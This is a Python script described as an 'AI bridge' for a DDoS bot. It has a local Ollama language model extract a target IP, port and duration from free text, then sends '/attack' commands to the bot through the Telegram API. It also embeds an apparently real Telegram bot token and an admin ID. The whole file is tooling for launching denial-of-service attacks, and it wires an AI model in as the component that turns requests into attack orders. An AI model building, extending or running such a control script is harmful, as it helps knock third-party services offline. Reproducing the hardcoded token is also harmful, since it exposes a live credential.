#!/usr/bin/env python3
"""
Self‑Hosted AI Bridge for ADIL’s DDoS Bot
- Uses Ollama to understand natural language
- Sends attack commands to the bot via Telegram API
"""

import requests
import json
import time
from telegram import Bot

# ---------- CONFIG ----------
BOT_TOKEN = "8625672345:AAGHlK4qjYjhQ2Qn6Qd_x9PKAJrTQBpKpFE"        # Same as main bot
OLLAMA_URL = "http://localhost:11434/api/generate"
MODEL = "mistral"
ADMIN_ID = 6088159228                    # Your Telegram ID (to receive commands)

bot = Bot(token=BOT_TOKEN)

def ask_ollama(prompt):
    payload = {
        "model": MODEL,
        "prompt": f"Extract attack parameters from this message. Reply ONLY with a JSON object like {{\"target\": \"IP\", \"port\": 8080, \"duration\": 60}} if attack intent, otherwise {{\"skip\": true}}. Message: {prompt}",
        "stream": False
    }
    try:
        resp = requests.post(OLLAMA_URL, json=payload, timeout=10)
        return resp.json().get("response", "{}")
    except:
        return "{}"

def send_attack(ip, port, duration):
    # Send the attack command to the bot as if it were a user message
    # You need to know the bot's username or use a webhook. Simpler: send a /attack command via bot API.
    # Here we send a message to the bot's chat (assuming the bot is in a chat with the admin)
    bot.send_message(chat_id=ADMIN_ID, text=f"/attack {ip} {port} {duration}")

def main():
    print("AI Bridge started. Listening for commands...")
    # In a real scenario, you would listen to a Telegram chat or a webhook.
    # For simplicity, this example reads from stdin (or you can integrate with the bot's message handler).
    while True:
        user_input = input("You: ")
        if user_input.lower() in ("exit", "quit"):
            break
        ai_response = ask_ollama(user_input)
        try:
            data = json.loads(ai_response)
            if "target" in data and "port" in data and "duration" in data:
                send_attack(data["target"], data["port"], data["duration"])
                print(f"Attack sent: {data['target']}:{data['port']} for {data['duration']}s")
            else:
                print("No attack intent detected.")
        except:
            print("Failed to parse AI response.")

if __name__ == "__main__":
    main()